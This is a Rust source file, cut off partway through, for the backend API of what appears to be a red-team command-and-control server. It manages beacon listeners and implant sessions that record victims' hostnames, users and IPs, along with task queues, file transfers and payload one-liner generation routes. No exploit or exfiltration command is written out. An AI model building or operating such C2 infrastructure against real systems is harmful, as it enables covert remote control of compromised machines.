use std::collections::HashMap;
use std::path::PathBuf;
use std::sync::{Mutex, OnceLock};

use axum::Json;
use axum::body::Body;
use axum::extract::{FromRequestParts, Multipart, Path, Query, Request, State};
use axum::http::{HeaderMap, HeaderValue, header};
use axum::middleware::Next;
use axum::response::{IntoResponse, Response};
use axum::routing::{get, post};
use axum::Router;
use base64::Engine;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use sqlx::Row;
use tokio::sync::watch;
use uuid::Uuid;

use crate::db::{DatabaseError, sqlite_time_now};
use crate::server::{ApiError, AppState, Authenticated};

fn text(payload: &Value, key: &str) -> String {
    payload
        .get(key)
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim()
        .to_owned()
}

fn required(payload: &Value, key: &str) -> Result<String, ApiError> {
    let value = text(payload, key);
    if value.is_empty() {
        Err(ApiError::BadRequest(format!("{key} is required")))
    } else {
        Ok(value)
    }
}

fn new_id(prefix: &str) -> String {
    format!("{prefix}_{}", Uuid::new_v4().simple())
}

fn supported_listener_type(value: &str) -> bool {
    matches!(
        value,
        "http" | "http_beacon" | "https_beacon" | "tcp_reverse" | "websocket"
    )
}

fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\"'\"'"))
}

fn powershell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "''"))
}

async fn listener_implant_token(
    state: &AppState,
    row: &sqlx::sqlite::SqliteRow,
) -> Result<String, ApiError> {
    let encrypted = row
        .try_get::<String, _>("encryption_key")
        .unwrap_or_default();
    if encrypted.starts_with("v1:") {
        return crate::secrets::decrypt_for_state(state, &encrypted);
    }
    let stored = row.get::<String, _>("implant_token");
    if stored.len() == 64 && stored.bytes().all(|byte| byte.is_ascii_hexdigit()) {
        return Err(ApiError::Conflict(
            "listener credential is not recoverable; recreate the listener before building payloads"
                .into(),
        ));
    }
    Ok(stored)
}

struct RunningListener {
    stop: watch::Sender<bool>,
    generation: String,
}

fn running_listeners() -> &'static Mutex<HashMap<String, RunningListener>> {
    static LISTENERS: OnceLock<Mutex<HashMap<String, RunningListener>>> = OnceLock::new();
    LISTENERS.get_or_init(|| Mutex::new(HashMap::new()))
}

#[derive(Clone)]
struct BeaconRuntime {
    app: AppState,
    listener_id: String,
    token_hash: String,
}

fn configured_path(payload: &Value, key: &str, default: &str) -> String {
    payload
        .get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .unwrap_or(default)
        .to_owned()
}

fn validate_route_path(value: &str) -> Result<String, ApiError> {
    if value == "/"
        || !value.starts_with('/')
        || value.contains('*')
        || value.contains('{')
        || value.contains('}')
        || value.contains("//")
        || value.contains('?')
        || value.contains('#')
        || value.chars().any(char::is_whitespace)
    {
        return Err(ApiError::BadRequest(format!(
            "invalid listener route path: {value}"
        )));
    }
    Ok(value.to_owned())
}

fn beacon_authorized(headers: &HeaderMap, expected_hash: &str) -> bool {
    let token = headers
        .get(header::AUTHORIZATION)
        .and_then(|value| value.to_str().ok())
        .and_then(|value| value.strip_prefix("Bearer "))
        .or_else(|| {
            headers
                .get("x-implant-token")
                .and_then(|value| value.to_str().ok())
        });
    token.is_some_and(|token| {
        hex::encode(Sha256::digest(token.as_bytes())) == expected_hash
    })
}

pub async fn require_permission(
    State(state): State<AppState>,
    request: Request,
    next: Next,
) -> Result<Response, ApiError> {
    let permission = match request.method().as_str() {
        "GET" | "HEAD" => "c2:read",
        "DELETE" => "c2:delete",
        _ => "c2:write",
    };
    let (mut parts, body) = request.into_parts();
    let authenticated = Authenticated::from_request_parts(&mut parts, &state).await?;
    if !authenticated.0.has_permission(permission) {
        return Err(ApiError::Forbidden(format!(
            "missing permission: {permission}"
        )));
    }
    Ok(next.run(Request::from_parts(parts, body)).await)
}

fn listener_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "project_id": row.try_get::<Option<String>, _>("project_id").ok().flatten(),
        "name": row.get::<String, _>("name"),
        "type": row.get::<String, _>("type"),
        "bind_host": row.get::<String, _>("bind_host"),
        "bind_port": row.get::<i64, _>("bind_port"),
        "profile_id": row.try_get::<Option<String>, _>("profile_id").ok().flatten(),
        "config": serde_json::from_str::<Value>(&row.get::<String, _>("config_json")).unwrap_or_else(|_| json!({})),
        "remark": row.get::<String, _>("remark"),
        "owner_user_id": row.try_get::<Option<String>, _>("owner_user_id").ok().flatten(),
        "status": row.get::<String, _>("status"),
        "created_at": row.get::<String, _>("created_at"),
        "started_at": row.try_get::<Option<String>, _>("started_at").ok().flatten(),
        "last_error": row.try_get::<Option<String>, _>("last_error").ok().flatten(),
        "secret_set": !row.get::<String, _>("implant_token").is_empty(),
    })
}

fn session_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "listener_id": row.get::<String, _>("listener_id"),
        "implant_uuid": row.get::<String, _>("implant_uuid"),
        "hostname": row.try_get::<Option<String>, _>("hostname").ok().flatten(),
        "username": row.try_get::<Option<String>, _>("username").ok().flatten(),
        "os": row.try_get::<Option<String>, _>("os").ok().flatten(),
        "arch": row.try_get::<Option<String>, _>("arch").ok().flatten(),
        "pid": row.get::<i64, _>("pid"),
        "process_name": row.try_get::<Option<String>, _>("process_name").ok().flatten(),
        "is_admin": row.get::<i64, _>("is_admin") != 0,
        "internal_ip": row.try_get::<Option<String>, _>("internal_ip").ok().flatten(),
        "external_ip": row.try_get::<Option<String>, _>("external_ip").ok().flatten(),
        "sleep_seconds": row.get::<i64, _>("sleep_seconds"),
        "jitter_percent": row.get::<i64, _>("jitter_percent"),
        "status": row.get::<String, _>("status"),
        "first_seen_at": row.get::<String, _>("first_seen_at"),
        "last_check_in": row.get::<String, _>("last_check_in"),
        "metadata": serde_json::from_str::<Value>(&row.get::<String, _>("metadata_json")).unwrap_or_else(|_| json!({})),
        "note": row.get::<String, _>("note"),
    })
}

fn task_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "session_id": row.get::<String, _>("session_id"),
        "task_type": row.get::<String, _>("task_type"),
        "payload": serde_json::from_str::<Value>(&row.get::<String, _>("payload_json")).unwrap_or_else(|_| json!({})),
        "status": row.get::<String, _>("status"),
        "result_text": row.try_get::<Option<String>, _>("result_text").ok().flatten(),
        "result_blob_path": row.try_get::<Option<String>, _>("result_blob_path").ok().flatten(),
        "error": row.try_get::<Option<String>, _>("error").ok().flatten(),
        "source": row.get::<String, _>("source"),
        "conversation_id": row.try_get::<Option<String>, _>("conversation_id").ok().flatten(),
        "approval_status": row.try_get::<Option<String>, _>("approval_status").ok().flatten(),
        "created_at": row.get::<String, _>("created_at"),
        "sent_at": row.try_get::<Option<String>, _>("sent_at").ok().flatten(),
        "started_at": row.try_get::<Option<String>, _>("started_at").ok().flatten(),
        "completed_at": row.try_get::<Option<String>, _>("completed_at").ok().flatten(),
        "duration_ms": row.get::<i64, _>("duration_ms"),
    })
}

fn event_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "level": row.get::<String, _>("level"),
        "category": row.get::<String, _>("category"),
        "session_id": row.try_get::<Option<String>, _>("session_id").ok().flatten(),
        "task_id": row.try_get::<Option<String>, _>("task_id").ok().flatten(),
        "message": row.get::<String, _>("message"),
        "data": row.try_get::<Option<String>, _>("data_json").ok().flatten().and_then(|value| serde_json::from_str::<Value>(&value).ok()),
        "created_at": row.get::<String, _>("created_at"),
    })
}

fn profile_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "name": row.get::<String, _>("name"),
        "user_agent": row.try_get::<Option<String>, _>("user_agent").ok().flatten(),
        "uris": serde_json::from_str::<Value>(&row.get::<String, _>("uris_json")).unwrap_or_else(|_| json!([])),
        "request_headers": row.try_get::<Option<String>, _>("request_headers_json").ok().flatten(),
        "response_headers": row.try_get::<Option<String>, _>("response_headers_json").ok().flatten(),
        "body_template": row.try_get::<Option<String>, _>("body_template").ok().flatten(),
        "jitter_min_ms": row.get::<i64, _>("jitter_min_ms"),
        "jitter_max_ms": row.get::<i64, _>("jitter_max_ms"),
        "created_at": row.get::<String, _>("created_at"),
    })
}

fn file_json(row: &sqlx::sqlite::SqliteRow) -> Value {
    json!({
        "id": row.get::<String, _>("id"),
        "session_id": row.get::<String, _>("session_id"),
        "task_id": row.try_get::<Option<String>, _>("task_id").ok().flatten(),
        "direction": row.get::<String, _>("direction"),
        "remote_path": row.get::<String, _>("remote_path"),
        "local_path": row.get::<String, _>("local_path"),
        "size_bytes": row.get::<i64, _>("size_bytes"),
        "sha256": row.try_get::<Option<String>, _>("sha256").ok().flatten(),
        "created_at": row.get::<String, _>("created_at"),
    })
}

async fn emit_event(
    state: &AppState,
    level: &str,
    category: &str,
    session_id: Option<&str>,
    task_id: Option<&str>,
    message: &str,
    data: Value,
) {
    let _ = sqlx::query(
        "INSERT INTO c2_events (id, level, category, session_id, task_id, message, data_json, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
    )
    .bind(new_id("e"))
    .bind(level)
    .bind(category)
    .bind(session_id)
    .bind(task_id)
    .bind(message)
    .bind(data.to_string())
    .bind(sqlite_time_now())
    .execute(state.db.pool())
    .await;
}

pub fn router() -> Router<AppState> {
    Router::new()
        .route(
            "/api/c2/listeners",
            get(list_listeners).post(create_listener),
        )
        .route(
            "/api/c2/listeners/{id}",
            get(get_listener)
                .put(update_listener)
                .delete(delete_listener),
        )
        .route("/api/c2/listeners/{id}/start", post(start_listener))
        .route("/api/c2/listeners/{id}/stop", post(stop_listener))
        .route(
            "/api/c2/sessions",
            get(list_sessions).delete(delete_sessions),
        )
        .route(
            "/api/c2/sessions/{id}",
            get(get_session).delete(delete_session),
        )
        .route("/api/c2/sessions/{id}/sleep", axum::routing::put(set_sleep))
        .route("/api/c2/sessions/{id}/note", axum::routing::put(set_note))
        .route("/api/c2/sessions/{id}/tasks", post(create_session_task))
        .route(
            "/api/c2/tasks",
            get(list_tasks).post(create_task).delete(delete_tasks),
        )
        .route("/api/c2/tasks/{id}", get(get_task))
        .route("/api/c2/tasks/{id}/cancel", post(cancel_task))
        .route("/api/c2/tasks/{id}/wait", get(wait_task))
        .route(
            "/api/c2/tasks/{id}/result-file",
            get(download_result_file),
        )
        .route("/api/c2/payloads/oneliner", post(payload_oneliner))
        .route("/api/c2/payloads/build", post(payload_build))
        .route("/api/c2/payloads/{id}/download", get(payload_download))
        .route(
            "/api/c2/events",
            get(list_events).delete(delete_events),
        )
        .route("/api/c2/events/stream", get(stream_events))
        .route(
            "/api/c2/profiles",
            get(list_profiles).post(create_profile),
        )
        .route(
            "/api/c2/profiles/{id}",
            get(get_profile)
                .put(update_profile)
                .delete(delete_profile),
        )
        .route(
            "/api/c2/files",
            get(list_files),
        )
        .route("/api/c2/files/upload", post(upload_file))
}

async fn list_listeners(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    let project_id = query.get("project_id").map(String::as_str).unwrap_or("");
    let rows = sqlx::query(
        "SELECT id, project_id, name, type, bind_host, bind_port, profile_id, implant_token, config_json, remark, owner_user_id, status, created_at, started_at, last_error FROM c2_listeners WHERE (? = '' OR project_id = ?) ORDER BY created_at DESC",
    )
    .bind(project_id)
    .bind(project_id)
    .fetch_all(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let mut visible = Vec::new();
    for row in rows {
        if authenticated.0.scope == "all"
            || authorize_listener_row(
                &state,
                &authenticated,
                &row.get::<String, _>("id"),
            )
            .await
            .is_ok()
        {
            visible.push(row);
        }
    }
    Ok(Json(json!({
        "listeners": visible.iter().map(listener_json).collect::<Vec<_>>()
    })))
}

async fn create_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let name = required(&payload, "name")?;
    let listener_type = required(&payload, "type")?;
    if !supported_listener_type(&listener_type) {
        return Err(ApiError::BadRequest(
            "listener type must be http, http_beacon, https_beacon, tcp_reverse or websocket"
                .into(),
        ));
    }
    ensure_project_access(
        &state,
        &authenticated,
        payload.get("project_id").and_then(Value::as_str),
    )
    .await?;
    let bind_host = payload
        .get("bind_host")
        .and_then(Value::as_str)
        .filter(|value| !value.trim().is_empty())
        .unwrap_or("127.0.0.1");
    let bind_port = payload
        .get("bind_port")
        .and_then(Value::as_i64)
        .ok_or_else(|| ApiError::BadRequest("bind_port is required".into()))?;
    if !(1..=65535).contains(&bind_port) {
        return Err(ApiError::BadRequest("invalid bind_port".into()));
    }
    let id = new_id("l");
    let now = sqlite_time_now();
    let capture_token = Uuid::new_v4().simple().to_string();
    let token_hash = hex::encode(Sha256::digest(capture_token.as_bytes()));
    let token_ciphertext = crate::secrets::encrypt_for_state(&state, &capture_token)?;
    sqlx::query(
        "INSERT INTO c2_listeners (id, project_id, name, type, bind_host, bind_port, profile_id, encryption_key, implant_token, status, config_json, remark, owner_user_id, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 'stopped', ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(payload.get("project_id").and_then(Value::as_str).filter(|value| !value.is_empty()))
    .bind(name)
    .bind(listener_type)
    .bind(bind_host)
    .bind(bind_port)
    .bind(payload.get("profile_id").and_then(Value::as_str).filter(|value| !value.is_empty()))
    .bind(token_ciphertext)
    .bind(&token_hash)
    .bind(payload.get("config").cloned().unwrap_or_else(|| json!({})).to_string())
    .bind(payload.get("remark").and_then(Value::as_str).unwrap_or_default())
    .bind(&authenticated.0.user.id)
    .bind(&now)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({
        "listener": listener_json(&row),
        "implant_token": capture_token,
    })))
}

async fn listener_row(
    state: &AppState,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    sqlx::query(
        "SELECT id, project_id, name, type, bind_host, bind_port, profile_id, encryption_key, implant_token, config_json, remark, owner_user_id, status, created_at, started_at, last_error FROM c2_listeners WHERE id = ?",
    )
    .bind(id)
    .fetch_optional(state.db.pool())
    .await
    .map_err(DatabaseError::from)?
    .ok_or_else(|| ApiError::NotFound("listener not found".into()))
}

async fn ensure_project_access(
    state: &AppState,
    authenticated: &Authenticated,
    project_id: Option<&str>,
) -> Result<(), ApiError> {
    let Some(project_id) = project_id.filter(|value| !value.is_empty()) else {
        return Ok(());
    };
    if state.db.get_project(project_id).await?.is_none() {
        return Err(ApiError::NotFound("project not found".into()));
    }
    if state
        .db
        .user_can_access_project(
            &authenticated.0.user.id,
            &authenticated.0.scope,
            project_id,
        )
        .await?
    {
        Ok(())
    } else {
        Err(ApiError::Forbidden("project access denied".into()))
    }
}

async fn authorize_listener_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = listener_row(state, id).await?;
    if authenticated.0.scope == "all"
        || row.try_get::<Option<String>, _>("owner_user_id").ok().flatten().as_deref()
            == Some(authenticated.0.user.id.as_str())
    {
        return Ok(row);
    }
    let project_id = row
        .try_get::<Option<String>, _>("project_id")
        .ok()
        .flatten();
    if let Some(project_id) = project_id.as_deref()
        && state
            .db
            .user_can_access_project(
                &authenticated.0.user.id,
                &authenticated.0.scope,
                project_id,
            )
            .await?
    {
        return Ok(row);
    }
    let assigned = sqlx::query_scalar::<_, i64>(
        "SELECT EXISTS(SELECT 1 FROM rbac_resource_assignments WHERE user_id = ? AND resource_type = 'c2_listener' AND resource_id = ?)",
    )
    .bind(&authenticated.0.user.id)
    .bind(id)
    .fetch_one(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if assigned != 0 {
        Ok(row)
    } else {
        Err(ApiError::Forbidden("listener access denied".into()))
    }
}

async fn authorize_session_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = session_row(state, id).await?;
    authorize_listener_row(
        state,
        authenticated,
        &row.get::<String, _>("listener_id"),
    )
    .await?;
    Ok(row)
}

async fn authorize_task_row(
    state: &AppState,
    authenticated: &Authenticated,
    id: &str,
) -> Result<sqlx::sqlite::SqliteRow, ApiError> {
    let row = task_row(state, id).await?;
    authorize_session_row(
        state,
        authenticated,
        &row.get::<String, _>("session_id"),
    )
    .await?;
    Ok(row)
}

async fn get_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn update_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    let current = authorize_listener_row(&state, &authenticated, &id).await?;
    let name = if payload.get("name").is_some() {
        required(&payload, "name")?
    } else {
        current.get::<String, _>("name")
    };
    let bind_host = payload
        .get("bind_host")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .unwrap_or_else(|| current.get::<String, _>("bind_host"));
    let bind_port = payload
        .get("bind_port")
        .and_then(Value::as_i64)
        .unwrap_or_else(|| current.get::<i64, _>("bind_port"));
    if !(1..=65535).contains(&bind_port) {
        return Err(ApiError::BadRequest("invalid bind_port".into()));
    }
    if current.get::<String, _>("status") == "running"
        && (bind_host != current.get::<String, _>("bind_host")
            || bind_port != current.get::<i64, _>("bind_port"))
    {
        return Err(ApiError::Conflict(
            "cannot modify bind address while listener is running".into(),
        ));
    }
    let config = payload
        .get("config")
        .cloned()
        .unwrap_or_else(|| {
            serde_json::from_str(&current.get::<String, _>("config_json")).unwrap_or_else(|_| json!({}))
        });
    let project_id = payload
        .get("project_id")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .or_else(|| current.try_get::<Option<String>, _>("project_id").ok().flatten());
    let profile_id = payload
        .get("profile_id")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .or_else(|| current.try_get::<Option<String>, _>("profile_id").ok().flatten());
    let remark = payload
        .get("remark")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .unwrap_or_else(|| current.get::<String, _>("remark"));
    sqlx::query(
        "UPDATE c2_listeners SET name = ?, project_id = ?, bind_host = ?, bind_port = ?, profile_id = ?, remark = ?, config_json = ? WHERE id = ?",
    )
    .bind(name)
    .bind(project_id)
    .bind(bind_host)
    .bind(bind_port)
    .bind(profile_id)
    .bind(remark)
    .bind(config.to_string())
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn delete_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    if row.get::<String, _>("status") == "running" {
        return Err(ApiError::Conflict("stop listener before deleting".into()));
    }
    sqlx::query("DELETE FROM c2_listeners WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    Ok(Json(json!({ "deleted": true })))
}

async fn start_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    let row = authorize_listener_row(&state, &authenticated, &id).await?;
    let listener_type = row.get::<String, _>("type");
    if !matches!(listener_type.as_str(), "http" | "http_beacon") {
        return Err(ApiError::BadRequest(format!(
            "listener type {listener_type} cannot be started by the Rust runtime; use http_beacon"
        )));
    }
    let config: Value = serde_json::from_str(&row.get::<String, _>("config_json"))
        .unwrap_or_else(|_| json!({}));
    let checkin_path = validate_route_path(&configured_path(
        &config,
        "beacon_check_in_path",
        "/check_in",
    ))?;
    let tasks_path = validate_route_path(&configured_path(
        &config,
        "beacon_tasks_path",
        "/tasks",
    ))?;
    let result_path = validate_route_path(&configured_path(
        &config,
        "beacon_result_path",
        "/result",
    ))?;
    let bind_host = row.get::<String, _>("bind_host");
    let bind_port = row.get::<i64, _>("bind_port");
    let bind_address = format!("{bind_host}:{bind_port}");
    let tcp = tokio::net::TcpListener::bind(&bind_address)
        .await
        .map_err(|error| {
            ApiError::Conflict(format!(
                "failed to bind listener at {bind_address}: {error}"
            ))
        })?;
    let generation = Uuid::new_v4().to_string();
    let (stop_tx, mut stop_rx) = watch::channel(false);
    {
        let mut listeners = running_listeners()
            .lock()
            .map_err(|_| ApiError::Internal("listener registry lock poisoned".into()))?;
        if listeners.contains_key(&id) {
            return Err(ApiError::Conflict("listener is already running".into()));
        }
        listeners.insert(
            id.clone(),
            RunningListener {
                stop: stop_tx,
                generation: generation.clone(),
            },
        );
    }
    let runtime = BeaconRuntime {
        app: state.clone(),
        listener_id: id.clone(),
        token_hash: row.get::<String, _>("implant_token"),
    };
    let app = Router::new()
        .route(&checkin_path, post(beacon_checkin))
        .route(&tasks_path, get(beacon_tasks))
        .route(&result_path, post(beacon_result))
        .with_state(runtime);
    let serve_state = state.clone();
    let serve_id = id.clone();
    tokio::spawn(async move {
        let result = axum::serve(tcp, app)
            .with_graceful_shutdown(async move {
                while !*stop_rx.borrow() {
                    if stop_rx.changed().await.is_err() {
                        break;
                    }
                }
            })
            .await;
        if let Ok(mut listeners) = running_listeners().lock()
            && listeners
                .get(&serve_id)
                .is_some_and(|listener| listener.generation == generation)
        {
            listeners.remove(&serve_id);
        }
        if let Err(error) = result {
            let message = format!("listener runtime stopped unexpectedly: {error}");
            let _ = sqlx::query(
                "UPDATE c2_listeners SET status = 'failed', last_error = ? WHERE id = ?",
            )
            .bind(&message)
            .bind(&serve_id)
            .execute(serve_state.db.pool())
            .await;
            emit_event(
                &serve_state,
                "error",
                "listener",
                None,
                None,
                &message,
                json!({"listener_id": serve_id}),
            )
            .await;
        }
    });
    sqlx::query(
        "UPDATE c2_listeners SET status = 'running', started_at = ?, last_error = NULL WHERE id = ?",
    )
    .bind(sqlite_time_now())
    .bind(&id)
    .execute(state.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    emit_event(
        &state,
        "info",
        "listener",
        None,
        None,
        "listener started",
        json!({
            "listener_id": id,
            "address": bind_address,
            "check_in_path": checkin_path,
            "tasks_path": tasks_path,
            "result_path": result_path,
        }),
    )
    .await;
    let row = listener_row(&state, &id).await?;
    Ok(Json(json!({ "listener": listener_json(&row) })))
}

async fn stop_listener(
    State(state): State<AppState>,
    authenticated: Authenticated,
    Path(id): Path<String>,
) -> Result<Json<Value>, ApiError> {
    authorize_listener_row(&state, &authenticated, &id).await?;
    if let Ok(mut listeners) = running_listeners().lock()
        && let Some(running) = listeners.remove(&id)
    {
        let _ = running.stop.send(true);
    }
    sqlx::query("UPDATE c2_listeners SET status = 'stopped' WHERE id = ?")
        .bind(&id)
        .execute(state.db.pool())
        .await
        .map_err(DatabaseError::from)?;
    emit_event(&state, "info", "listener", None, None, "listener stopped", json!({"listener_id": id})).await;
    Ok(Json(json!({ "stopped": true })))
}

async fn beacon_checkin(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized(
            "invalid implant credentials".into(),
        ));
    }
    let implant_uuid = text(&payload, "implant_uuid");
    let implant_uuid = if implant_uuid.is_empty() {
        let user_agent = headers
            .get(header::USER_AGENT)
            .and_then(|value| value.to_str().ok())
            .unwrap_or_default();
        let session_token = headers
            .get("x-session-token")
            .and_then(|value| value.to_str().ok())
            .unwrap_or_default();
        let digest = hex::encode(Sha256::digest(
            format!("{}{}{}", runtime.listener_id, user_agent, session_token).as_bytes(),
        ));
        format!("http_{}", &digest[..24])
    } else {
        implant_uuid
    };
    if implant_uuid.len() > 256 {
        return Err(ApiError::BadRequest("implant_uuid is too long".into()));
    }
    let hostname = text(&payload, "hostname");
    let username = text(&payload, "username");
    let os = text(&payload, "os");
    let arch = text(&payload, "arch");
    let pid = payload.get("pid").and_then(Value::as_i64).unwrap_or(0);
    let process_name = text(&payload, "process_name");
    let is_admin = payload
        .get("is_admin")
        .and_then(Value::as_bool)
        .unwrap_or(false) as i64;
    let internal_ip = text(&payload, "internal_ip");
    let external_ip = text(&payload, "external_ip");
    let user_agent = text(&payload, "user_agent");
    let sleep_seconds = payload
        .get("sleep_seconds")
        .and_then(Value::as_i64)
        .unwrap_or(5)
        .clamp(1, 86_400);
    let jitter_percent = payload
        .get("jitter_percent")
        .and_then(Value::as_i64)
        .unwrap_or(0)
        .clamp(0, 100);
    let metadata = payload
        .get("metadata")
        .filter(|value| value.is_object())
        .cloned()
        .unwrap_or_else(|| json!({}))
        .to_string();
    let now = sqlite_time_now();
    let existing = sqlx::query_scalar::<_, String>(
        "SELECT id FROM c2_sessions WHERE listener_id = ? AND implant_uuid = ?",
    )
    .bind(&runtime.listener_id)
    .bind(&implant_uuid)
    .fetch_optional(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let session_id = if let Some(session_id) = existing {
        sqlx::query(
            "UPDATE c2_sessions SET hostname = COALESCE(NULLIF(?, ''), hostname), username = COALESCE(NULLIF(?, ''), username), os = COALESCE(NULLIF(?, ''), os), arch = COALESCE(NULLIF(?, ''), arch), pid = ?, process_name = COALESCE(NULLIF(?, ''), process_name), is_admin = ?, internal_ip = COALESCE(NULLIF(?, ''), internal_ip), external_ip = COALESCE(NULLIF(?, ''), external_ip), user_agent = COALESCE(NULLIF(?, ''), user_agent), sleep_seconds = ?, jitter_percent = ?, status = 'active', last_check_in = ?, metadata_json = ? WHERE id = ?",
        )
        .bind(&hostname)
        .bind(&username)
        .bind(&os)
        .bind(&arch)
        .bind(pid)
        .bind(&process_name)
        .bind(is_admin)
        .bind(&internal_ip)
        .bind(&external_ip)
        .bind(&user_agent)
        .bind(sleep_seconds)
        .bind(jitter_percent)
        .bind(&now)
        .bind(&metadata)
        .bind(&session_id)
        .execute(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        session_id
    } else {
        let session_id = new_id("s");
        sqlx::query(
            "INSERT INTO c2_sessions (id, listener_id, implant_uuid, hostname, username, os, arch, pid, process_name, is_admin, internal_ip, external_ip, user_agent, sleep_seconds, jitter_percent, status, first_seen_at, last_check_in, metadata_json, note) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'active', ?, ?, ?, '')",
        )
        .bind(&session_id)
        .bind(&runtime.listener_id)
        .bind(&implant_uuid)
        .bind(if hostname.is_empty() { "unknown" } else { &hostname })
        .bind(&username)
        .bind(if os.is_empty() { "unknown" } else { &os })
        .bind(if arch.is_empty() { "unknown" } else { &arch })
        .bind(pid)
        .bind(&process_name)
        .bind(is_admin)
        .bind(&internal_ip)
        .bind(&external_ip)
        .bind(&user_agent)
        .bind(sleep_seconds)
        .bind(jitter_percent)
        .bind(&now)
        .bind(&now)
        .bind(&metadata)
        .execute(runtime.app.db.pool())
        .await
        .map_err(DatabaseError::from)?;
        session_id
    };
    let task = take_next_task(&runtime.app, &session_id).await?;
    emit_event(
        &runtime.app,
        "info",
        "session",
        Some(&session_id),
        task.as_ref().and_then(|value| value["id"].as_str()),
        "beacon checked in",
        json!({"listener_id": runtime.listener_id, "has_tasks": task.is_some()}),
    )
    .await;
    Ok(Json(json!({
        "session_id": session_id,
        "sleep_seconds": sleep_seconds,
        "jitter_percent": jitter_percent,
        "has_tasks": task.is_some(),
        "task": task,
    })))
}

async fn take_next_task(app: &AppState, session_id: &str) -> Result<Option<Value>, ApiError> {
    let row = sqlx::query(&format!(
        "{} WHERE session_id = ? AND status = 'queued' ORDER BY created_at, id LIMIT 1",
        task_select()
    ))
    .bind(session_id)
    .fetch_optional(app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let Some(row) = row else {
        return Ok(None);
    };
    let id = row.get::<String, _>("id");
    let now = sqlite_time_now();
    sqlx::query(
        "UPDATE c2_tasks SET status = 'running', sent_at = COALESCE(sent_at, ?), started_at = COALESCE(started_at, ?) WHERE id = ? AND status = 'queued'",
    )
    .bind(&now)
    .bind(&now)
    .bind(&id)
    .execute(app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    let updated = task_row(app, &id).await?;
    Ok(Some(task_json(&updated)))
}

async fn beacon_tasks(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Result<Json<Value>, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
        return Err(ApiError::Unauthorized(
            "invalid implant credentials".into(),
        ));
    }
    let session_id = query
        .get("session_id")
        .map(String::as_str)
        .filter(|value| !value.is_empty())
        .ok_or_else(|| ApiError::BadRequest("session_id is required".into()))?;
    let belongs = sqlx::query_scalar::<_, i64>(
        "SELECT COUNT(*) FROM c2_sessions WHERE id = ? AND listener_id = ?",
    )
    .bind(session_id)
    .bind(&runtime.listener_id)
    .fetch_one(runtime.app.db.pool())
    .await
    .map_err(DatabaseError::from)?;
    if belongs == 0 {
        return Err(ApiError::NotFound("session not found".into()));
    }
    let mut tasks = Vec::new();
    for _ in 0..10 {
        let Some(task) = take_next_task(&runtime.app, session_id).await? else {
            break;
        };
        tasks.push(task);
    }
    Ok(Json(json!({"tasks": tasks})))
}

async fn beacon_result(
    axum::extract::State(runtime): axum::extract::State<BeaconRuntime>,
    headers: HeaderMap,
    Json(payload): Json<Value>,
) -> Result<Json<Value>, ApiError> {
    if !beacon_authorized(&headers, &runtime.token_hash) {
